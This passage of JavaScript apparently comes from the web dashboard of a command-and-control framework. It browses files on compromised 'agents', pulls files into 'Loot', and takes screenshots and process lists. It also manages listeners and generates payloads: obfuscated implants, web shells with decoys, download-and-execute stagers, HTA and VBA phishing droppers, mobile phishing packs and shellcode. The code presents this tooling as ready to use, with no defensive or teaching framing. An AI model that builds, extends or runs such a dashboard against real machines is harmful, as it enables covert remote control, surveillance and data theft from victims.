        const fullPath = normBase + sep + name;
        html += '<span style="color:var(--text-muted)">' + dirMatch[1] + '  &lt;DIR&gt;  </span>' +
          '<a href="#" onclick="browseDir(\'' + fullPath.replace(/\\/g,'\\\\').replace(/'/g,"\\'") + '\');return false;" ' +
          'style="color:var(--cyan);cursor:pointer;text-decoration:none;font-weight:600;" ' +
          'onmouseover="this.style.textDecoration=\'underline\'" onmouseout="this.style.textDecoration=\'none\'">' +
          '📁 ' + name + '</a>\n';
        continue;
      }
      // Match: file lines with size
      const fileMatch = trimmed.match(/^(\d{2}\/\d{2}\/\d{4}\s+\d{2}:\d{2}\s+[AP]M)\s+([\d,]+)\s+(.+)$/);
      if (fileMatch) {
        const fname = fileMatch[3];
        const fpath = (normBase + sep + fname).replace(/\\/g,'\\\\').replace(/'/g,"\\'");
        const agent = getSelectedFBAgent();
        html += '<span style="color:var(--text-muted)">' + fileMatch[1] + '  ' + fileMatch[2].padStart(14) + '  </span>' +
          '<span style="color:var(--text-primary);">📄 ' + fname + '</span>' +
          ' <a href="#" onclick="fbDownload(\''+agent+'\',\''+fpath+'\');return false;" style="font-size:10px;color:var(--green);text-decoration:none;margin-left:6px;" title="Download file">⬇</a>\n';
        continue;
      }
    } else {
      // Parse ls -la output: drwxr-xr-x 2 root root 4096 Jan 1 12:00 dirname
      const lsMatch = trimmed.match(/^([d\-lrwxsStT]{10})\s+\d+\s+\S+\s+\S+\s+[\d,]+\s+\w+\s+\d+\s+[\d:]+\s+(.+)$/);
      if (lsMatch && lsMatch[2] !== '.' && lsMatch[2] !== '..') {
        const perms = lsMatch[1];
        const name = lsMatch[2];
        if (perms.startsWith('d')) {
          const fullPath = (normBase === '' ? '/' : normBase) + '/' + name;
          html += '<span style="color:var(--text-muted)">' + perms + '  </span>' +
            '<a href="#" onclick="browseDir(\'' + fullPath.replace(/'/g,"\\'") + '\');return false;" ' +
            'style="color:var(--cyan);cursor:pointer;text-decoration:none;font-weight:600;" ' +
            'onmouseover="this.style.textDecoration=\'underline\'" onmouseout="this.style.textDecoration=\'none\'">' +
            '📁 ' + name + '</a>\n';
          continue;
        } else if (perms.startsWith('l')) {
          html += '<span style="color:var(--text-muted)">' + perms + '  </span>' +
            '<span style="color:var(--accent-light);">🔗 ' + name + '</span>\n';
          continue;
        } else {
          const fullFilePath = ((normBase === '' ? '/' : normBase) + '/' + name).replace(/'/g,"\\'");
          const agent = getSelectedFBAgent();
          html += '<span style="color:var(--text-muted)">' + perms + '  </span>' +
            '<span style="color:var(--text-primary);">📄 ' + name + '</span>' +
            ' <a href="#" onclick="fbDownload(\''+agent+'\',\''+fullFilePath+'\');return false;" style="font-size:10px;color:var(--green);text-decoration:none;margin-left:6px;" title="Download file">⬇</a>\n';
          continue;
        }
      }
    }
    // Default: render line as-is (volume info, summary lines, etc.)
    html += '<span style="color:var(--text-muted)">' + trimmed.replace(/</g,'&lt;').replace(/>/g,'&gt;') + '</span>\n';
  }
  return html;
}

async function browseFiles() {
  const agent = getSelectedFBAgent(); if (!agent) return;
  fbCurrentOS = getAgentOS(agent);
  const defaultPath = fbCurrentOS === 'windows' ? 'C:\\' : '/';
  const path = document.getElementById('fb-path').value || defaultPath;
  fbCurrentPath = path;
  const output = document.getElementById('fb-output');
  output.textContent = 'Requesting directory listing...';
  const cmdLabel = fbCurrentOS === 'windows' ? 'dir ' + path : '$ ls -la ' + path;

  try {
    const resp = await fetch('/api/filebrowser?agent='+encodeURIComponent(agent)+'&path='+encodeURIComponent(path));
    const data = await resp.json();
    if (data.error) { output.textContent = 'Error: ' + data.error; return; }
    output.innerHTML = '<span style="color:var(--green)">Task queued (ID: '+data.task_id.substring(0,8)+')</span>\n\nWaiting for agent check-in...\nResults will appear below.';

    // Poll for result
    for (let i = 0; i < 20; i++) {
      await new Promise(r => setTimeout(r, 3000));
      const detail = await fetchJ('/api/agent/' + agent);
      if (detail.tasks && detail.tasks.length > 0) {
        const task = detail.tasks.find(t => data.task_id.startsWith(t.id) || t.id.startsWith(data.task_id.substring(0,8)));
        if (task && task.output && task.status !== 'pending' && task.status !== 'sent') {
          const parsed = parseDirOutput(task.output, path);
          output.innerHTML = '<div style="margin-bottom:8px;padding-bottom:6px;border-bottom:1px solid var(--border);display:flex;align-items:center;justify-content:space-between;">' +
            '<div>' + fbBreadcrumb(path) + '</div>' +
            '<span style="color:var(--text-muted);font-size:10px;">📁 click to nav · ⬇ click to download</span></div>' + parsed;
          return;
        }
      }
    }
    output.innerHTML += '\n\nTimeout - check agent tasks.';
  } catch(e) { output.textContent = 'Error: ' + e.message; }
}

function browseDir(path) {
  document.getElementById('fb-path').value = path;
  browseFiles();
}

// Trigger a file download from an agent path
async function fbDownload(agent, remotePath) {
  const out = document.getElementById('fb-output');
  const prev = out.innerHTML;
  out.innerHTML += '\n<span style="color:var(--accent-light)">⬇ Queuing download: ' + remotePath.replace(/</g,'&lt;') + '...</span>';
  try {
    const resp = await fetch('/api/download?agent='+encodeURIComponent(agent)+'&path='+encodeURIComponent(remotePath));
    const data = await resp.json();
    if (data.error) { out.innerHTML = prev + '\n<span style="color:var(--red)">Error: '+data.error+'</span>'; return; }
    out.innerHTML = prev + '\n<span style="color:var(--green)">✓ Download task queued (ID: '+data.task_id.substring(0,8)+'). Check Loot when agent checks in.</span>';
  } catch(e) { out.innerHTML = prev + '\n<span style="color:var(--red)">'+e.message+'</span>'; }
}

// Build a breadcrumb from a path string
function fbBreadcrumb(path) {
  const sep = fbCurrentOS === 'windows' ? '\\' : '/';
  const parts = path.replace(/^[\/\\]+|[\/\\]+$/g,'').split(/[\/\\]/);
  let built = fbCurrentOS === 'windows' ? '' : '/';
  const crumbs = parts.filter(Boolean).map((p, i) => {
    built += (i === 0 && fbCurrentOS === 'windows' ? '' : sep) + p;
    const dest = built;
    return '<a href="#" onclick="browseDir(\''+dest.replace(/\\/g,'\\\\').replace(/'/g,"\\'")+'\');return false;" style="color:var(--accent-light);text-decoration:none;" onmouseover="this.style.textDecoration=\'underline\'" onmouseout="this.style.textDecoration=\'none\'">'+p+'</a>';
  });
  const root = fbCurrentOS === 'windows' ? '' : '<a href="#" onclick="browseDir(\'/\');return false;" style="color:var(--text-muted);text-decoration:none;">/</a>';
  return root + crumbs.join('<span style="color:var(--text-muted);margin:0 3px;">'+sep+'</span>');
}

async function requestScreenshot() {
  const agent = getSelectedFBAgent(); if (!agent) return;
  const output = document.getElementById('ss-output');
  output.innerHTML = '<div style="text-align:center;color:var(--accent-light);padding:20px;">📸 Screenshot requested...<br><br>Waiting for agent check-in.<br>Result will appear in agent task history.</div>';

  try {
    const resp = await fetch('/api/screenshot?agent='+encodeURIComponent(agent));
    const data = await resp.json();
    if (data.error) { output.innerHTML = '<div style="color:var(--red);padding:20px;">'+data.error+'</div>'; return; }
    output.innerHTML = '<div style="text-align:center;padding:20px;"><div style="color:var(--green);margin-bottom:8px;">Screenshot task queued</div><div style="color:var(--text-muted);font-size:12px;">ID: '+data.task_id.substring(0,8)+'<br>Check agent detail for the captured image.</div></div>';
  } catch(e) { output.innerHTML = '<div style="color:var(--red);">'+e.message+'</div>'; }
}

async function requestProcessList() {
  const agent = getSelectedFBAgent(); if (!agent) return;
  const output = document.getElementById('ps-output');
  output.textContent = 'Requesting process list...';

  try {
    const resp = await fetch('/api/processlist?agent='+encodeURIComponent(agent));
    const data = await resp.json();
    if (data.error) { output.textContent = 'Error: ' + data.error; return; }
    output.innerHTML = '<span style="color:var(--green)">Task queued (ID: '+data.task_id.substring(0,8)+')</span>\n\nWaiting for agent...';

    for (let i = 0; i < 20; i++) {
      await new Promise(r => setTimeout(r, 3000));
      const detail = await fetchJ('/api/agent/' + agent);
      if (detail.tasks && detail.tasks.length > 0) {
        const task = detail.tasks.find(t => data.task_id.startsWith(t.id) || t.id.startsWith(data.task_id.substring(0,8)));
        if (task && task.output && task.status !== 'pending' && task.status !== 'sent') {
          output.innerHTML = '<span style="color:var(--green)">$ ps aux</span>\n\n' + task.output;
          return;
        }
      }
    }
    output.innerHTML += '\n\nTimeout - check agent tasks.';
  } catch(e) { output.textContent = 'Error: ' + e.message; }
}

async function addNote() {
  const agent = getSelectedFBAgent(); if (!agent) return;
  const input = document.getElementById('note-input');
  const text = input.value.trim();
  if (!text) return;

  await fetch('/api/notes?agent='+encodeURIComponent(agent), {
    method: 'POST', headers: {'Content-Type':'application/json'},
    body: JSON.stringify({text: text})
  });
  input.value = '';
  loadNotes(agent);
}

async function loadNotes(agent) {
  const list = document.getElementById('notes-list');
  try {
    const notes = await fetchJ('/api/notes?agent='+encodeURIComponent(agent));
    if (!notes || notes.length === 0) {
      list.innerHTML = '<div style="color:var(--text-muted);font-size:12px;padding:8px;">No notes yet.</div>';
      return;
    }
    list.innerHTML = notes.map(n =>
      '<div style="background:var(--bg-input);border:1px solid var(--border);border-radius:6px;padding:10px;margin-bottom:6px;">'+
      '<div style="display:flex;justify-content:space-between;font-size:11px;color:var(--text-muted);margin-bottom:4px;">'+
      '<span style="color:var(--accent-light);font-weight:600;">'+n.author+'</span>'+
      '<span>'+n.timestamp+'</span></div>'+
      '<div style="font-size:13px;">'+n.text+'</div></div>'
    ).join('');
  } catch(e) { list.innerHTML = '<div style="color:var(--red);">'+e.message+'</div>'; }
}

async function searchOutput() {
  const query = document.getElementById('search-input').value.trim();
  if (!query) return;
  const results = document.getElementById('search-results');
  results.innerHTML = '<div style="color:var(--text-muted);padding:8px;">Searching...</div>';

  try {
    const data = await fetchJ('/api/search?q='+encodeURIComponent(query));
    if (!data || data.length === 0) {
      results.innerHTML = '<div style="color:var(--text-muted);padding:8px;">No results found for "'+query+'"</div>';
      return;
    }
    results.innerHTML = data.map(r =>
      '<div style="background:var(--bg-input);border:1px solid var(--border);border-radius:6px;padding:10px;margin-bottom:6px;">'+
      '<div style="display:flex;justify-content:space-between;font-size:11px;margin-bottom:4px;">'+
      '<span style="color:var(--accent-light);font-weight:600;">'+r.agent+'</span>'+
      '<span style="color:var(--text-muted);">'+r.type+' | '+r.time+'</span></div>'+
      '<div style="font-size:12px;color:var(--cyan);margin-bottom:4px;font-family:monospace;">$ '+r.command+'</div>'+
      '<div style="font-size:12px;font-family:monospace;color:var(--text-primary);max-height:100px;overflow-y:auto;white-space:pre-wrap;">'+r.output+'</div></div>'
    ).join('');
  } catch(e) { results.innerHTML = '<div style="color:var(--red);">'+e.message+'</div>'; }
}

// Update file browser agent selector on refresh
function updateFBAgentSelector(agents) {
  window._cachedAgents = agents;
  const sel = document.getElementById('fb-agent');
  if (!sel) return;
  const cur = sel.value;
  sel.innerHTML = '<option value="">Select an agent...</option>' + agents.map(a =>
    '<option value="'+escHtml(a.name)+'" '+(a.name===cur?'selected':'')+'>'+escHtml(a.name)+' ('+a.os+' / '+escHtml(a.hostname)+')</option>'
  ).join('');

  // Update OS-specific buttons if agent selected
  if (sel.value) {
    fbCurrentOS = getAgentOS(sel.value);
    updateFBQuickButtons();
    loadNotes(sel.value);
  }
}

document.getElementById('fb-agent').addEventListener('change', function() {
  if (this.value) {
    fbCurrentOS = getAgentOS(this.value);
    updateFBQuickButtons();
    loadNotes(this.value);
  }
});

// ──── Listener Management ────
async function startListener(name) {
  try {
    const resp = await fetch('/api/listener/start?name='+encodeURIComponent(name));
    const data = await resp.json();
    if (data.error) { alert('Error: ' + data.error); return; }
    refreshAll();
  } catch(e) { alert('Error: ' + e.message); }
}

async function stopListener(name) {
  if (!confirm('Stop listener "'+name+'"?')) return;
  try {
    const resp = await fetch('/api/listener/stop?name='+encodeURIComponent(name));
    const data = await resp.json();
    if (data.error) { alert('Error: ' + data.error); return; }
    refreshAll();
  } catch(e) { alert('Error: ' + e.message); }
}

function onListenerTypeChange() {
  const typ = document.getElementById('ln-type').value;
  const isSMB = typ === 'smb';
  document.getElementById('ln-bind-wrap').style.display = isSMB ? 'none' : '';
  document.getElementById('ln-profile-wrap').style.display = isSMB ? 'none' : '';
  document.getElementById('ln-smb-note').style.display = isSMB ? 'block' : 'none';
}

async function createListener(savePreset) {
  const name = document.getElementById('ln-name').value.trim();
  const typ = document.getElementById('ln-type').value;
  const bind = document.getElementById('ln-bind').value.trim();
  const profile = document.getElementById('ln-profile').value;
  if (typ === 'smb') { alert('SMB is agent-side — use the SMB Pivot card in the Terminal tab to start a named pipe relay on an agent.'); return; }
  if (!name || !bind) { alert('Name and bind address are required'); return; }

  try {
    const resp = await fetch('/api/listener/create', {
      method:'POST', headers:{'Content-Type':'application/json'},
      body: JSON.stringify({name:name, type:typ, bind:bind, profile:profile, save:savePreset})
    });
    const data = await resp.json();
    if (data.error) { alert('Error: ' + data.error); return; }
    document.getElementById('ln-name').value = '';
    document.getElementById('ln-bind').value = '';
    refreshAll();
  } catch(e) { alert('Error: ' + e.message); }
}

async function savePresetOnly() {
  const name = document.getElementById('ln-name').value.trim();
  const typ = document.getElementById('ln-type').value;
  const bind = document.getElementById('ln-bind').value.trim();
  const profile = document.getElementById('ln-profile').value;
  if (!name || !bind) { alert('Name and bind address are required'); return; }

  try {
    const resp = await fetch('/api/presets', {
      method:'POST', headers:{'Content-Type':'application/json'},
      body: JSON.stringify({action:'save', name:name, type:typ, bind:bind, profile:profile})
    });
    const data = await resp.json();
    if (data.error) { alert('Error: ' + data.error); return; }
    document.getElementById('ln-name').value = '';
    document.getElementById('ln-bind').value = '';
    loadPresets();
  } catch(e) { alert('Error: ' + e.message); }
}

async function loadPresets() {
  const container = document.getElementById('presets-list');
  if (!container) return;
  try {
    const presets = await fetchJ('/api/presets');
    window._cachedPresets = presets;
    populateListenerSelector();
    populateBackdoorListeners();
    if (!presets || presets.length === 0) {
      container.innerHTML = '<div style="color:var(--text-muted);font-size:13px;padding:12px;text-align:center;">No saved presets.<br><span style="font-size:11px;">Create a listener and save it as a preset for quick reuse.</span></div>';
      return;
    }
    container.innerHTML = presets.map(p =>
      '<div style="display:flex;align-items:center;justify-content:space-between;padding:10px 12px;background:var(--bg-input);border:1px solid var(--border);border-radius:8px;margin-bottom:6px;">' +
      '<div>' +
        '<div style="font-weight:600;font-size:13px;color:var(--text-primary);">'+p.name+'</div>' +
        '<div style="font-size:11px;color:var(--text-muted);font-family:monospace;">'+p.type.toUpperCase()+' · '+p.bind+' · '+p.profile+'</div>' +
      '</div>' +
      '<div style="display:flex;gap:6px;">' +
        '<button class="qbtn" onclick="usePreset(\''+p.name+'\')" style="padding:5px 12px;font-size:11px;background:rgba(124,58,237,0.15);color:var(--accent-light);">🚀 Launch</button>' +
        '<button class="qbtn" onclick="deletePreset(\''+p.name+'\')" style="padding:5px 8px;font-size:11px;color:#ef4444;">✕</button>' +
      '</div></div>'
    ).join('');
  } catch(e) { container.innerHTML = '<div style="color:var(--red);">'+e.message+'</div>'; }
}

async function usePreset(name) {
  try {
    const resp = await fetch('/api/presets', {
      method:'POST', headers:{'Content-Type':'application/json'},
      body: JSON.stringify({action:'use', name:name})
    });
    const data = await resp.json();
    if (data.error) { alert('Error: ' + data.error); return; }
    refreshAll();
  } catch(e) { alert('Error: ' + e.message); }
}

async function deletePreset(name) {
  if (!confirm('Delete preset "'+name+'"?')) return;
  try {
    const resp = await fetch('/api/presets', {
      method:'POST', headers:{'Content-Type':'application/json'},
      body: JSON.stringify({action:'delete', name:name})
    });
    const data = await resp.json();
    if (data.error) { alert('Error: ' + data.error); return; }
    loadPresets();
  } catch(e) { alert('Error: ' + e.message); }
}

// ──── Payload Generator ────
function populateListenerSelector() {
  const sel = document.getElementById('pl-listener-select');
  if (!sel) return;
  const cur = sel.value;
  let opts = '<option value="">-- Select a listener or preset --</option>';
  const host = window.location.hostname;

  // Add running listeners
  if (window._cachedListeners && window._cachedListeners.length > 0) {
    opts += '<optgroup label="Active Listeners">';
    window._cachedListeners.forEach(l => {
      if (l.status === 'running') {
        const proto = (l.type||'').toLowerCase() === 'https' ? 'https' : 'http';
        const bind = (l.bind||'').replace('0.0.0.0', l.host || host);
        const url = proto + '://' + bind;
        opts += '<option value="'+url+'">'+l.name+' ('+url+')</option>';
      }
    });
    opts += '</optgroup>';
  }

  // Add presets
  if (window._cachedPresets && window._cachedPresets.length > 0) {
    opts += '<optgroup label="Saved Presets">';
    window._cachedPresets.forEach(p => {
      const proto = (p.type||'http').toLowerCase() === 'https' ? 'https' : 'http';
      const bind = (p.bind||'').replace('0.0.0.0', host);
      const url = proto + '://' + bind;
      opts += '<option value="'+url+'">💾 '+p.name+' ('+url+')</option>';
    });
    opts += '</optgroup>';
  }

  sel.innerHTML = opts;
  if (cur) sel.value = cur;

  // Auto-fill URL if only one running listener and field is empty
  if (!cur && window._cachedListeners) {
    const running = window._cachedListeners.filter(l => l.status === 'running');
    if (running.length === 1) {
      const proto = (running[0].type||'').toLowerCase() === 'https' ? 'https' : 'http';
      const bind = (running[0].bind||'').replace('0.0.0.0', running[0].host || host);
      const urlEl = document.getElementById('pl-url');
      if (urlEl && !urlEl.value) urlEl.value = proto + '://' + bind;
    }
  }
}

// ──── Payload Generator — type card system ────
const PL_TYPES = {
  agent: [
    { value:'exe',        icon:'🪟', name:'Windows EXE',   desc:'amd64 · PE executable',      badge:'WINDOWS', bc:'rgba(99,102,241,0.15)', btc:'var(--violet-light)' },
    { value:'exe-garble', icon:'🪟', name:'Windows EXE',   desc:'Garble obfuscated',           badge:'OBFUSC',  bc:'rgba(139,92,246,0.25)', btc:'#c4b5fd' },
    { value:'dll',        icon:'📦', name:'Windows DLL',   desc:'rundll32 · regsvr32 · side',  badge:'DLL',     bc:'rgba(99,102,241,0.15)', btc:'var(--violet-light)' },
    { value:'elf',        icon:'🐧', name:'Linux ELF',     desc:'amd64 · ELF binary',          badge:'LINUX',   bc:'rgba(6,182,212,0.15)',  btc:'var(--cyan)' },
    { value:'elf-garble', icon:'🐧', name:'Linux ELF',     desc:'Garble obfuscated',           badge:'OBFUSC',  bc:'rgba(6,182,212,0.25)',  btc:'var(--cyan-light)' },
    { value:'darwin',     icon:'🍎', name:'macOS',         desc:'darwin/amd64 · Intel',        badge:'MACOS',   bc:'rgba(255,255,255,0.06)',btc:'#e5e7eb' },
  ],
  shell: [
    { value:'aspx', icon:'🌐', name:'ASPX Shell',    desc:'IIS / ASP.NET · 404 decoy',     badge:'IIS',    bc:'rgba(6,182,212,0.15)', btc:'var(--cyan)' },
    { value:'php',  icon:'🌐', name:'PHP Shell',     desc:'Apache · Nginx · 5 exec methods',badge:'PHP',    bc:'rgba(6,182,212,0.15)', btc:'var(--cyan)' },
    { value:'jsp',  icon:'🌐', name:'JSP Shell',     desc:'Tomcat / Java EE',               badge:'JAVA',   bc:'rgba(6,182,212,0.15)', btc:'var(--cyan)' },
  ],
  stager: [
    { value:'powershell', icon:'💻', name:'PowerShell', desc:'Download + exec cradle',    badge:'WINDOWS', bc:'rgba(99,102,241,0.15)', btc:'var(--violet-light)' },
    { value:'bash',       icon:'💻', name:'Bash',       desc:'curl / wget stager',        badge:'LINUX',   bc:'rgba(6,182,212,0.15)',  btc:'var(--cyan)' },
    { value:'python',     icon:'🐍', name:'Python',     desc:'Cross-platform · SSL',      badge:'CROSS',   bc:'rgba(6,182,212,0.15)',  btc:'var(--cyan)' },
  ],
  phishing: [
    { value:'hta', icon:'📧', name:'HTA App',     desc:'No macro warning · IE / MSHTA', badge:'PHISH', bc:'rgba(239,68,68,0.12)', btc:'#fca5a5' },
    { value:'vba', icon:'📧', name:'VBA Macro',   desc:'Word / Excel · AutoOpen',       badge:'PHISH', bc:'rgba(239,68,68,0.12)', btc:'#fca5a5' },
  ],
  mobile: [
    { value:'android', icon:'📱', name:'Android Pack',   desc:'Stager + phishing page',   badge:'APK',      bc:'rgba(6,182,212,0.15)', btc:'var(--cyan)' },
    { value:'ios',     icon:'🍎', name:'iOS Pack',       desc:'MDM profile + phishing',   badge:'IOS',      bc:'rgba(255,255,255,0.06)',btc:'#e5e7eb' },
    { value:'app',     icon:'📲', name:'Fake App',       desc:'30+ templates · full UI',  badge:'30+ TMPL', bc:'rgba(99,102,241,0.15)', btc:'var(--violet-light)' },
  ],
  shellcode: [
    { value:'shellcode', icon:'💉', name:'Donut PIC',    desc:'x64 shellcode · in-memory', badge:'SHELLCODE', bc:'rgba(239,68,68,0.12)', btc:'#fca5a5' },
  ],
  cimplant: [
    { value:'c-exe', icon:'🪟', name:'C Implant EXE', desc:'PhantomImplant C · profile-aware', badge:'C EXE', bc:'rgba(99,102,241,0.15)', btc:'var(--violet-light)' },
    { value:'c-dll', icon:'📦', name:'C Implant DLL', desc:'DllMain · side-loadable',         badge:'C DLL', bc:'rgba(99,102,241,0.15)', btc:'var(--violet-light)' },
  ],
};

let _plCurrentType = '';

function plCategory(cat) {
  // Update tab buttons
  ['agent','shell','stager','phishing','mobile','shellcode','cimplant'].forEach(c => {
    const btn = document.getElementById('plcat-'+c);
    if (btn) { btn.className = c === cat ? 'pl-cat-btn pl-cat-active' : 'pl-cat-btn'; }
  });
  // Render cards
  const grid = document.getElementById('pl-type-cards');
  const types = PL_TYPES[cat] || [];
  grid.innerHTML = types.map(t =>
    '<div class="pl-type-card' + (_plCurrentType === t.value ? ' selected' : '') + '" onclick="plSelectType(\'' + t.value + '\')" id="plcard-' + t.value + '">' +
    '<div class="pt-icon">' + t.icon + '</div>' +
    '<div class="pt-name">' + t.name + '</div>' +
    '<div class="pt-desc">' + t.desc + '</div>' +
    '<span class="pt-badge" style="background:' + t.bc + ';color:' + t.btc + '">' + t.badge + '</span>' +
    '</div>'
  ).join('');
  // Preload app templates when Mobile tab is opened
  if (cat === 'mobile') loadAppTemplates();
}

function plSelectType(val) {
  _plCurrentType = val;
  // Update all card selection states
  document.querySelectorAll('.pl-type-card').forEach(c => c.classList.remove('selected'));
  const card = document.getElementById('plcard-'+val);
  if (card) card.classList.add('selected');
  // Sync hidden select
  const sel = document.getElementById('pl-type');
  if (sel) sel.value = val;
  // Update badge
  const all = Object.values(PL_TYPES).flat();
  const meta = all.find(t => t.value === val);
  const badge = document.getElementById('pl-selected-badge');
  if (badge && meta) {
    badge.textContent = meta.icon + ' ' + meta.name + ' · ' + meta.badge;
    badge.style.background = meta.bc;
    badge.style.color = meta.btc;
    badge.style.borderColor = meta.btc.replace('var(--','').replace(')','');
  }
  onPayloadTypeChange();
}

function selectObf(val) {
  ['none','strip','garble'].forEach(v => {
    const el = document.getElementById('obf-'+v);
    if (!el) return;
    const active = v === val;
    el.style.border = active ? '2px solid var(--violet)' : '1px solid var(--border)';
    el.style.background = active ? 'var(--violet-dim)' : 'var(--bg-input)';
    el.querySelector('span:nth-child(2)').style.color = active ? 'var(--violet-light)' : 'var(--text-muted)';
    el.querySelector('input').checked = active;
  });
}

function onListenerSelect() {
  const sel = document.getElementById('pl-listener-select');
  if (sel.value) {
    document.getElementById('pl-url').value = sel.value;
  }
}

function onPayloadTypeChange() {
  const type = document.getElementById('pl-type').value;
  const appRow = document.getElementById('pl-app-row');
  if (type === 'app' || type === 'android') {
    appRow.style.display = 'block';
    loadAppTemplates();
  } else {
    appRow.style.display = 'none';
  }
  // DLL usage hint
  var hint = document.getElementById('pl-dll-hint');
  if (hint) hint.style.display = type === 'dll' ? 'block' : 'none';
  // C implant failover hint
  var cHint = document.getElementById('pl-cimplant-hint');
  if (cHint) cHint.style.display = (type === 'c-exe' || type === 'c-dll') ? 'block' : 'none';

  // Sync obfuscation radio to match the selected type
  const isGarble = type === 'exe-garble' || type === 'elf-garble';
  if (isGarble) {
    const radio = document.querySelector('input[name="pl-obfuscation"][value="garble"]');
    if (radio) radio.checked = true;
  } else {
    const radio = document.querySelector('input[name="pl-obfuscation"][value="none"]');
    if (radio) radio.checked = true;
  }
}

async function loadAppTemplates() {
  const sel = document.getElementById('pl-app-template');
  if (!sel) return;
  if (window._appTemplatesLoaded && sel.options.length > 1) return; // already loaded

  sel.innerHTML = '<option>Loading templates...</option>';
  try {
    const resp = await fetch('/api/payload/apps');
    if (!resp.ok) { sel.innerHTML = '<option>⚠ Auth required — refresh page</option>'; return; }
    const templates = await resp.json();
    if (!Array.isArray(templates) || templates.length === 0) {
      sel.innerHTML = '<option>⚠ No templates found</option>'; return;
    }
    // Group by category
    const cats = {};
    templates.forEach(t => { (cats[t.category] = cats[t.category]||[]).push(t); });
    let html = '';
    Object.keys(cats).sort().forEach(cat => {
      html += '<optgroup label="── '+cat+' ──">';
      cats[cat].forEach(t => {
        html += '<option value="'+t.name+'">'+t.icon+' '+t.display+' ('+t.perms+' perms)</option>';
      });
      html += '</optgroup>';
    });
    sel.innerHTML = html;
    window._appTemplatesLoaded = true;
  } catch(e) {
    sel.innerHTML = '<option>⚠ Failed: '+e.message+'</option>';
  }
}

async function loadPayloadHistory() {
  const table = document.getElementById('payload-history-table');
  if (!table) return;
  try {
    const history = await fetchJ('/api/payload/history');
    if (!history || history.length === 0) {
      table.innerHTML = '<tr><td colspan="8" style="text-align:center;color:var(--text-muted);padding:20px">No payloads generated yet</td></tr>';
      return;
    }
    table.innerHTML = history.slice().reverse().map(p => {
      const dlBtn = p.exists
        ? '<a href="/api/payload/download?file='+encodeURIComponent(p.filepath)+'" class="qbtn" style="font-size:11px;padding:4px 10px;text-decoration:none;color:var(--cyan)">⬇ Download</a>'
        : '<span style="font-size:10px;color:var(--text-muted);padding:4px 8px;border:1px solid var(--border);border-radius:4px;display:inline-block;">⚠ Missing</span>';
      const delBtn = '<button onclick="deletePayloadHistory(\''+p.id+'\')" style="padding:4px 8px;font-size:11px;background:var(--red-dim);border:1px solid rgba(239,68,68,0.3);border-radius:4px;color:var(--red);cursor:pointer;margin-left:4px" title="Remove from history">✕</button>';
      return '<tr>' +
        '<td style="color:var(--violet-light);font-size:11px">'+p.id+'</td>' +
        '<td><span style="background:var(--violet-dim);color:var(--violet-light);padding:2px 7px;border-radius:8px;font-size:10px;font-weight:700">'+p.type+'</span></td>' +
        '<td style="font-family:monospace;font-size:11px;color:var(--text-primary)">'+p.filename+'</td>' +
        '<td style="color:var(--text-secondary)">'+p.size+'</td>' +
        '<td style="font-size:11px;color:var(--cyan);font-family:monospace">'+p.listener+'</td>' +
        '<td style="font-size:11px;color:var(--text-muted)">'+p.created_at+'</td>' +
        '<td style="white-space:nowrap">'+dlBtn+delBtn+'</td>' +
        '</tr>';
    }).join('');
  } catch(e) {}
}

async function deletePayloadHistory(id) {
  try {
    const resp = await fetch('/api/payload/history/delete', {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({id: id})
    });
    const data = await resp.json();
    if (data.success) loadPayloadHistory();
  } catch(e) {}
}

async function generatePayload() {
  const btn = document.getElementById('pl-btn');
  const output = document.getElementById('pl-output');
  const type = document.getElementById('pl-type').value;
  const url = document.getElementById('pl-url').value;
  const sleep = parseInt(document.getElementById('pl-sleep').value) || 10;
  const jitter = parseInt(document.getElementById('pl-jitter').value) || 20;
  const killDate = document.getElementById('pl-killdate').value;
  const workingTime = document.getElementById('pl-workingtime').value.trim();
  const appTemplate = document.getElementById('pl-app-template').value;
  const obfuscateLevel = (document.querySelector('input[name="pl-obfuscation"]:checked') || {}).value || 'none';

  // Derive effective type: if radio says garble and base type is plain exe/elf, use garble variant
  let effectiveType = type;
  if (obfuscateLevel === 'garble') {
    if (type === 'exe') effectiveType = 'exe-garble';
    else if (type === 'elf') effectiveType = 'elf-garble';
  }

  btn.textContent = 'Generating...';
  btn.disabled = true;
  output.innerHTML = '<div style="text-align:center;padding:50px 20px;"><div style="font-size:32px;margin-bottom:12px;animation:spin 1.2s linear infinite;display:inline-block;">⚙️</div><div style="color:var(--accent-light);font-size:14px;font-weight:600;">Building payload...</div><div style="color:var(--text-muted);font-size:12px;margin-top:4px;">This may take a moment for obfuscated builds</div></div><style>@keyframes spin{from{transform:rotate(0deg)}to{transform:rotate(360deg)}}</style>';

  try {
    const resp = await fetch('/api/payload/generate', {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({
        type: effectiveType,
        listener_url: url,
        sleep: sleep,
        jitter: jitter,
        kill_date: killDate,
        working_time: workingTime,
        app_template: appTemplate,
        obfuscate_level: obfuscateLevel
      })
    });
    const data = await resp.json();

    if (data.success) {
      const typeIcons = {exe:'🪟',elf:'🐧',darwin:'🍎',dll:'📦','svc-exe':'⚙️',aspx:'🌐',php:'🌐',jsp:'🌐',powershell:'💻',bash:'💻',python:'🐍',hta:'📧',vba:'📧',android:'📱',ios:'🍎',app:'📲',shellcode:'💉'};
      const icon = typeIcons[data.type] || typeIcons[effectiveType] || '📦';
      const obfBadge = obfuscateLevel === 'garble'
        ? '<span style="background:rgba(139,92,246,0.2);color:#a78bfa;padding:2px 8px;border-radius:4px;font-size:10px;font-weight:700;letter-spacing:1px;margin-left:6px;">GARBLED</span>'
        : obfuscateLevel === 'strip'
        ? '<span style="background:rgba(59,130,246,0.2);color:var(--blue);padding:2px 8px;border-radius:4px;font-size:10px;font-weight:700;letter-spacing:1px;margin-left:6px;">STRIPPED</span>'
        : '';

      // Header
      let d = '<div style="text-align:center;padding:16px 0 12px;">'
        + '<div style="font-size:36px;margin-bottom:6px;">' + icon + '</div>'
        + '<div style="color:var(--green);font-weight:700;font-size:15px;letter-spacing:0.3px;">Payload Ready ' + obfBadge + '</div>'
        + '</div>';

      // Divider + metadata grid
      d += '<div style="border-top:1px solid var(--border);margin:0 -16px;"></div>';
      d += '<div style="display:grid;grid-template-columns:1fr 1fr;margin:0 -16px;">';

      const fn = data.filename || '—';
      const sz = data.size || '—';
      const ty = data.type || effectiveType;
      const cb = url;
      const metaRows = [
        ['FILE', '<code style="color:var(--accent-light);font-size:11px;word-break:break-all;">' + fn + '</code>', true, false],
        ['SIZE', '<span style="color:var(--blue);font-weight:600;">' + sz + '</span>', true, true],
